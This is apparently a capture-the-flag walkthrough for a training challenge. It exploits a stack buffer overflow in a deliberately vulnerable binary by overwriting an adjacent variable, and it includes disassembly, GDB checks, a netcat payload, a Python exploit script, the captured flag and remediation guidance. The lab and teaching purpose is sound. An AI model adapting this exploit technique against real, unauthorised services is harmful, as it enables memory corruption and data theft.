

<br>

<div align="center">
  <h1>💥 Easy_Overflow Walkthrough 💥</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Buffer Overflow | <b>Difficulty:</b> Easy | <b>Points:</b> 100</p>
  <p><i>Date Completed: 18 December 2026</i></p>

[![Platform - Pentest Garage](https://img.shields.io/badge/Platform-Pentest%20Garage-blue?style=flat-square&logo=hackthebox)](https://pentestgarage.com)
[![Category - Buffer Overflow](https://img.shields.io/badge/Category-Buffer%20Overflow-orange?style=flat-square&logo=linux)](../README.md)
[![Status - Solved (100 PTS)](https://img.shields.io/badge/Status-Solved%20(100%20PTS)-brightgreen?style=flat-square)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1190%20%7C%20T1083%20%7C%20T1005-red?style=flat-square)](https://attack.mitre.org/)
</div>

---

## 🎯 Target & Mission Objective
> **Exploit a stack-based buffer overflow in an x86-64 ELF employee registration binary (`vuln`). Because `read(0, buffer, 0x100)` accepts up to 256 bytes into a 64-byte stack buffer without bounds checking or a stack canary, writing 76 padding bytes followed by a nonzero little-endian integer (`0x00000001`) overwrites the neighboring `check` variable at `[rbp-0x4]` without modifying the binary, triggering the hidden debug branch to disclose `/flag`.**

- **Target IP:** `172.31.25.229:30238`
- **Target Binary:** `vuln` (ELF 64-bit LSB PIE executable, x86-64, dynamically linked, not stripped)
- **Primary Attack Vector:** Stack-Based Buffer Overflow — Adjacent Local Variable Overwrite (CWE-121 / Data-Only Stack Corruption)

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-17_02-43-40.png" alt="Pentest Garage Easy_Overflow challenge overview modal" width="750px">
  <br><i>Figure 1: Pentest Garage portal challenge briefing for Easy_Overflow (Buffer Overflow, Easy, 100 pts).</i>
</div>

<br>

---

## 🔧 Tools & Technologies Used
| Tool | Purpose in Assessment |
| :--- | :--- |
| **`file` & `ls`** | Inspecting challenge workspace files, ELF architecture, linking, and stripping status. |
| **`checksec`** | Auditing binary mitigations (Full RELRO, No Stack Canary, NX, PIE, FORTIFY). |
| **`readelf`** | Checking ELF section headers for `.symtab` vs DWARF `.debug_*` symbols. |
| **`objdump`** | Disassembling `<main>` in Intel syntax to measure exact stack frame variable offsets. |
| **`gdb`** | Setting PIE-relative breakpoints and inspecting live stack memory before and after `read()`. |
| **`python3` & `nc`** | Crafting deterministic binary payloads (`\x01\x00\x00\x00`) and interacting with the remote TCP service. |

<br>

---

## 🧭 MITRE ATT&CK® Enterprise Mapping
| Tactic | Technique ID | Technique Name | Description in Challenge |
| :--- | :--- | :--- | :--- |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Delivering an oversized input payload to the TCP-exposed `vuln` service (`172.31.25.229:30238`) lacking bounds validation. |
| **Discovery** | `T1083` | File and Directory Discovery | Auditing the extracted challenge archive (`vuln`, `vuln.c`, `.vuln.c.swo`) and binary sections. |
| **Collection** | `T1005` | Data from Local System | Triggering the hidden `sendfile(1, open("/flag", 0), 0, 0x100)` execution path to read `/flag` over stdout. |

<br>

---

## 🔍 1. Binary & Workspace Reconnaissance

Extracting the downloadable challenge archive locally into `/home/kali/Downloads/f7885386-6582-42ba-a62e-17caf90ac71c-7d0ff2e2-78da-47c6-a0f7-9a122546c7c5-easy_overflow` provides the compiled `vuln` binary and its C source file `vuln.c`. The original `vuln` binary was kept unmodified throughout the analysis.

```bash
pwd
ls -la
file vuln
file vuln.c
checksec --file=./vuln
```

### Observed File Metadata & Binary Mitigations
- **`vuln`:** `ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=82577dcf7caa630929c967a3c7fbff584de0000, for GNU/Linux 3.2.0, not stripped`
- **`vuln.c`:** `C source, ASCII text` (498 bytes; `.vuln.c.swo` present as a local Vim swap file from inspection)

| Protection | `checksec` Status | Security Implication |
| :--- | :--- | :--- |
| **RELRO** | `Full RELRO` | GOT entries are read-only after startup; irrelevant here because control-flow / GOT hijacking is unnecessary. |
| **Stack Canary** | `No canary found` | No stack guard protects against linear overflows across local stack variables or saved frame pointers. |
| **NX** | `NX enabled` | Stack memory is non-executable, blocking injected shellcode (not needed to flip `check`). |
| **PIE** | `PIE enabled` | Base code address is randomized per execution, but relative `[rbp - offset]` stack distances inside `main` remain constant. |
| **Symbols** | `73 Symbols` | Standard ELF symbol table (`.symtab`) is present, though no source-level DWARF debugging symbols are included. |
| **FORTIFY** | `No` (`0` fortified / `2` fortifiable) | Compiler buffer-length fortification checks are disabled. |

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-18_01-56-40.png" alt="Terminal output showing ls -la, file vuln, and checksec results" width="750px">
  <br><i>Figure 2: Workspace enumeration, ELF type verification, and checksec security posture audit on ./vuln.</i>
</div>

<br>

---

## 📜 2. Source-Level Vulnerability Analysis

Inspecting `vuln.c` and checking ELF sections with `readelf` reveals both the exact memory-safety flaw and the available symbol metadata:

```bash
cat vuln.c
readelf -S ./vuln | grep -E 'debug|symtab'
```

### Vulnerable Source (`vuln.c`)
```c
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/sendfile.h>
#include <fcntl.h>

void __attribute__((constructor)) setup()
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
}

int main()
{
    int check = 0;
    char buffer[64];
    printf("Enter your name: ");
    read(0, buffer, 0x100);
    printf("Hello, %s\n", buffer);
    if(check) {
        printf("You win: ");
        sendfile(1, open("/flag", 0), 0, 0x100);
    } else {
        puts("You lose!");
    }
    return 0;
}
```

### Key Observations
1. **Unbounded Stack Read:** `buffer` allocates **64 bytes** (`char buffer[64]`), whereas `read(0, buffer, 0x100)` reads up to **256 bytes** (`0x100`) from `stdin`. Because `read()` does not track destination object size and does not append a NUL terminator, excess bytes spill past `buffer` into adjacent stack memory.
2. **Data-Only Win Condition:** Changing `check` from `0` to any nonzero integer satisfies `if(check)`, causing the binary to call `sendfile(1, open("/flag", 0), 0, 0x100)` directly to `stdout`.
3. **String Printing Behavior:** `printf("Hello, %s\n", buffer);` reads until a NUL byte (`\x00`). By writing a 4-byte little-endian `1` (`\x01\x00\x00\x00`) into `check`, the trailing zero bytes cleanly terminate `%s` after `0x01`.
4. **Symbol Availability:** `readelf` reports `[28] .symtab` (`SYMTAB`) with no `.debug_*` DWARF sections, meaning GDB inspection relies on disassembly register offsets relative to `$rbp`.

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-18_01-57-27.png" alt="cat vuln.c source code and readelf symtab output" width="750px">
  <br><i>Figure 3: Inspecting vuln.c source logic and verifying .symtab presence with readelf.</i>
</div>

<br>

---

## 🧬 3. Disassembly & Stack Frame Offset Calculation

Source declaration order never guarantees exact compiler stack layout—alignment padding and compiler optimization can introduce gaps between variables. We disassemble `<main>` in Intel syntax to measure the true compiled offsets:

```bash
objdump -d -M intel ./vuln | sed -n '/<main>:/,/^$/p'
```

### Critical Instructions in `main` (`0x1230`)
```asm
1238:  48 83 ec 50             sub    rsp,0x50                  ; Allocate 80-byte local stack frame
123c:  c7 45 fc 00 00 00 00    mov    DWORD PTR [rbp-0x4],0x0   ; int check = 0 at [rbp-0x4]
...
1254:  48 8d 45 b0             lea    rax,[rbp-0x50]            ; char buffer[64] starts at [rbp-0x50]
1258:  ba 00 01 00 00          mov    edx,0x100                 ; Read count = 256 bytes
1265:  e8 56 fe ff ff          call   10c0 <read@plt>           ; Vulnerable unbounded stack read
126a:  48 8d 45 b0             lea    rax,[rbp-0x50]            ; main+0x3a (immediately after read)
...
1282:  83 7d fc 00             cmp    DWORD PTR [rbp-0x4],0x0   ; Evaluate if (check != 0)
1286:  74 3f                   je     12c7 <main+0x97>          ; Jump to "You lose!" if check == 0
```

### Compiled Stack Frame Layout
Calculating the exact distance from the start of `buffer` to `check`:

```text
0x50 - 0x4 = 0x4c = 76 bytes
```

```text
Low Address
  [rbp - 0x50] .. [rbp - 0x11]   char buffer[64]   (64 bytes)
  [rbp - 0x10] .. [rbp - 0x05]   Alignment padding (12 bytes)   <-- 64 + 12 = 76 bytes total
  [rbp - 0x04] .. [rbp - 0x01]   int check         (4 bytes)    <-- Target overwrite!
  [rbp + 0x00] .. [rbp + 0x07]   Saved RBP         (8 bytes)    (Untouched by 80-byte input)
  [rbp + 0x08] .. [rbp + 0x0f]   Saved RIP         (8 bytes)    (Untouched by 80-byte input)
High Address
```

Notice why blindly sending 64 bytes + 4 bytes (`68` bytes) would fail: the compiler left **12 bytes of stack alignment padding** between the end of `buffer[64]` (`rbp-0x11`) and `check` (`rbp-0x4`). Only bytes **77–80** overwrite `check`, while stopping at 80 bytes leaves saved `RBP` and saved `RIP` intact so `main()` exits cleanly.

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-18_01-57-52.png" alt="objdump Intel disassembly of main showing stack offsets" width="750px">
  <br><i>Figure 4: Intel disassembly of main revealing buffer at [rbp-0x50], check at [rbp-0x4], and read size 0x100.</i>
</div>

<br>

---

## 🔬 4. Dynamic Stack Verification in GDB

To verify our static offset calculation dynamically, we generate an 80-byte `'A'` (`0x41`) probe and inspect the stack immediately after `read@plt` returns at `*main+0x3a` (`0x126a`, mapped at `0x000055555555526a` under GDB's default PIE base):

```bash
python3 -c "open('/tmp/easy_overflow_probe','wb').write(b'A'*80)"

gdb -q ./vuln \
  -ex 'set disassembly-flavor intel' \
  -ex 'break *main+0x3a' \
  -ex 'run < /tmp/easy_overflow_probe' \
  -ex 'p/x $rbp' \
  -ex 'p/x $rbp-0x50' \
  -ex 'p/x $rbp-0x4' \
  -ex 'x/80bx $rbp-0x50' \
  -ex 'x/wx $rbp-0x4' \
  -ex 'quit'
```

### Observed GDB Memory State
```text
$1 = 0x7fffffffdf30          ($rbp)
$2 = 0x7fffffffdee0          ($rbp-0x50 -> buffer)
$3 = 0x7fffffffdf2c          ($rbp-0x4  -> check)

0x7fffffffdee0 .. 0x7fffffffdf2f:  80 bytes of 0x41 ('A')
0x7fffffffdf2c:                    0x41414141
```

Checking the runtime distance confirms `0x7fffffffdf2c - 0x7fffffffdee0 = 0x4c` (**76 bytes**), and the 4-byte integer at `check` is completely overwritten with `0x41414141`.

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-18_01-59-52.png" alt="GDB memory inspection confirming 76-byte offset and check overwrite" width="750px">
  <br><i>Figure 5: GDB breakpoint at *main+0x3a verifying 80 bytes of 0x41 overwriting check ($rbp-0x4) to 0x41414141.</i>
</div>

<br>

---

## 💥 5. Payload Construction, Local Test & Remote Exploitation

### Step 1: Local Branch Verification
On x86-64 Linux, the 32-bit little-endian representation of integer `1` is `\x01\x00\x00\x00`. We construct the 80-byte payload (`76 * 'A' + \x01\x00\x00\x00`) and verify the execution branch locally:

```bash
python3 -c "open('/tmp/easy_overflow_win','wb').write(b'A'*76 + b'\x01\x00\x00\x00')"
./vuln < /tmp/easy_overflow_win
```

**Observed Local Output:**
```text
Enter your name: Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
You win:
```
*(No flag string prints locally because `/flag` only exists inside the remote challenge container.)*

### Step 2: Remote Exploitation via Netcat
Streaming the raw binary payload directly to the live Pentest Garage service at `172.31.25.229:30238`:

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*76 + b'\x01\x00\x00\x00')" \
  | nc -nv -w 3 172.31.25.229 30238
```

**Observed Remote Output:**
```text
(UNKNOWN) [172.31.25.229] 30238 (?) open
Enter your name: Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
You win: ctf{overflowing_variables_like_a_pro}
```

<div align="center">
  <img src="/images/walkthroughs/pg-easy-overflow/Screenshot_2026-12-18_02-02-02.png" alt="Local You win verification and remote netcat flag capture" width="750px">
  <br><i>Figure 6: Verifying the local win branch and capturing the remote flag via netcat on 172.31.25.229:30238.</i>
</div>

<br>

---

## 🐍 6. Reusable Python Exploit Script

A standalone exploit script is saved at [`scripts/solve.py`](https://github.com/root-amar/pentest-garage-walkthroughs/blob/main/Buffer%20Overflow/Easy_Overflow/scripts/solve.py) for reproducible execution without shell piping:

```python
#!/usr/bin/env python3
"""Exploit script for Pentest Garage - Easy_Overflow (Buffer Overflow)."""
import socket
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "172.31.25.229"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 30238

# 76 bytes reach [rbp-0x4] (check); little-endian int 1 triggers the win branch.
PAYLOAD = b"A" * 76 + b"\x01\x00\x00\x00"


def main() -> None:
    with socket.create_connection((HOST, PORT), timeout=5) as sock:
        sock.settimeout(2)
        try:
            prompt = sock.recv(4096)
            if prompt:
                sys.stdout.buffer.write(prompt)
                sys.stdout.buffer.flush()
        except socket.timeout:
            pass

        sock.sendall(PAYLOAD)
        sock.shutdown(socket.SHUT_WR)

        chunks = []
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)

        sys.stdout.buffer.write(b"".join(chunks))
        sys.stdout.buffer.flush()


if __name__ == "__main__":
    main()
```

Run against the challenge target:
```bash
python3 scripts/solve.py 172.31.25.229 30238
```

<br>

---

## 🏁 7. Flag Verification

```text
ctf{overflowing_variables_like_a_pro}
```

<br>

---

## 🔒 8. Vulnerability Risk Ratings & Defensive Hardening

### 📊 CVSS v3.1 Findings Matrix
| Finding | Severity | CVSS v3.1 Score | Vector String |
| :--- | :---: | :---: | :--- |
| **Stack-Based Buffer Overflow in `vuln` (`read` 256B into 64B Buffer)** | 🔴 **High** | **8.6** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L` |

<br>

<details>
<summary><b>Click to expand root cause analysis & secure C/compiler hardening guide</b></summary>
<br>

### 📌 Vulnerability Root Cause
The service passes a 64-byte stack buffer (`char buffer[64]`) to `read(0, buffer, 0x100)` with a read limit of 256 bytes (`0x100`). Because `vuln` is compiled without a stack canary (`No canary found`) or `FORTIFY_SOURCE`, an unauthenticated client can deterministically overwrite the neighboring `int check` variable 76 bytes past `buffer` (and can also smash saved `RBP`/`RIP` beyond byte 80, causing a process crash).

```c
// VULNERABLE CODE PATTERN
int check = 0;
char buffer[64];
read(0, buffer, 0x100);          // Reads 256 bytes into 64-byte array; no NUL termination
printf("Hello, %s\n", buffer);   // Relies on NUL terminator not guaranteed by read()
if (check) {
    sendfile(1, open("/flag", 0), 0, 0x100);
}
```

---

### 🔒 Secure Remediation & Compiler Hardening
1. **Enforce Destination Capacity and Explicit NUL Termination:**
   Bound `read()` to `sizeof(buffer) - 1`, check return errors, and explicitly terminate the string:
   ```c
   // SECURE CODE PATTERN
   char buffer[64];
   ssize_t n = read(STDIN_FILENO, buffer, sizeof(buffer) - 1);
   if (n < 0) {
       perror("read");
       return 1;
   }
   buffer[n] = '\0';
   ```
2. **Separate Authorization State from Untrusted Stack Frames:**
   Never guard privileged actions (`open("/flag", ...)`) with an unverified local stack flag positioned adjacent to user-controlled input buffers.
3. **Enable Modern Compiler & Linker Hardening:**
   Compile production C binaries with stack smashing protection and source fortification:
   ```bash
   gcc -O2 -D_FORTIFY_SOURCE=2 -fstack-protector-strong -fPIE -pie -Wl,-z,relro,-z,now vuln.c -o vuln
   ```

</details>

<br>

---

## 🧠 9. Key Learnings & Takeaways
- **Measure Offsets from Disassembly, Not Source Order:** Declaring `char buffer[64]` next to `int check` in C suggested a 64-byte offset, whereas `objdump` and GDB proved the compiler inserted 12 bytes of padding (`0x50 - 0x4 = 76` bytes).
- **PIE and NX Do Not Stop Data-Only Stack Overwrites:** Even with Full RELRO, NX, and PIE enabled, the absence of bounds checking and stack canaries allowed deterministic corruption of an adjacent local variable using only relative `$rbp` distances.
- **Verify Stack State Before Remote Exploitation:** Using a controlled `b'A'*80` probe at a PIE-relative breakpoint (`*main+0x3a`) confirmed exact memory overwrite alignment in `check` (`0x41414141`) prior to running the live exploit.

---
<div align="center">
  <i>Walkthrough completed on 18 December 2026. Documented for Pentest Garage Portfolio.</i>
</div>
